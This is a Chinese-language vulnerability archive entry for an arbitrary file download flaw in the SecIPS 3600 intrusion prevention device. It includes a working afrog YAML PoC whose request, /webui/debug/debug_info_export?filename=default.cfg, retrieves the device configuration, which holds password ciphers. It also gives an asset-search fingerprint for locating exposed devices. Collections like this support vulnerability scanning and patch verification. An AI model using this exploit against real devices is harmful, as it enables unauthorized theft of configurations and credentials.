---
title: 'secworld-secips-3600-debuginfo-readfile: 网神 SecIPS 3600 debug_info_export 任意文件下载'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 网神SecIPS 3600
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secworld-secips-3600-debuginfo-readfile.yaml
biupoc_url: https://poc.biu.life/ti/fwMVOYs-1ZzD_aGJcxi97U2QZRUc5owpJPU4EHL4q4f-qjKQUqjwdBqO7Wn9kF3i95VBwIZjaHVjCi8Fey8ZMjxsLWE747r9Geg2yv1olSOabu4sWRIpXCmnc2wHQqtm0IYw3lfUYPM4S8IRaAiq7aWDoA
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BD%91%E7%A5%9E-SecIPS-3600-debug_info_export-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1716.html
- https://github.com/Threekiii/Awesome-POC
- https://www.saury.net/poc-navigation
- https://peiqi.wgpsec.org/dynamic/
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/README.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/README.md
---

# secworld-secips-3600-debuginfo-readfile: 网神 SecIPS 3600 debug_info_export 任意文件下载

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fwMVOYs-1ZzD_aGJcxi97U2QZRUc5owpJPU4EHL4q4f-qjKQUqjwdBqO7Wn9kF3i95VBwIZjaHVjCi8Fey8ZMjxsLWE747r9Geg2yv1olSOabu4sWRIpXCmnc2wHQqtm0IYw3lfUYPM4S8IRaAiq7aWDoA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：网神SecIPS 3600
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

网神 SecIPS 3600 debug_info_export接口存在任意文件下载漏洞，攻击者通过漏洞可以获取服务器敏感文件app="网神-SecIPS"

## PoC

```yaml
id: secworld-secips-3600-debuginfo-readfile

info:
  name: 网神 SecIPS 3600 debug_info_export 任意文件下载
  author: zan8in
  severity: high
  verified: false
  description: |
    网神 SecIPS 3600 debug_info_export接口存在任意文件下载漏洞，攻击者通过漏洞可以获取服务器敏感文件
    app="网神-SecIPS"

rules:
  r0:
    request:
      method: GET
      path: /webui/debug/debug_info_export?filename=default.cfg
    expression: response.status == 200 && response.body.bcontains(b'user audit type') && response.body.bcontains(b'password cipher')
expression: r0()
```

独立文件：[`pocs/2025/2025_secworld-secips-3600-debuginfo-readfile-网神-secips-3600-debug-info-export-任意文件下载.yaml`](../../pocs/2025/2025_secworld-secips-3600-debuginfo-readfile-网神-secips-3600-debug-info-export-任意文件下载.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secworld-secips-3600-debuginfo-readfile.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BD%91%E7%A5%9E-SecIPS-3600-debug_info_export-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1716.html
- https://github.com/Threekiii/Awesome-POC
- https://www.saury.net/poc-navigation
- https://peiqi.wgpsec.org/dynamic/
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/README.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/README.md
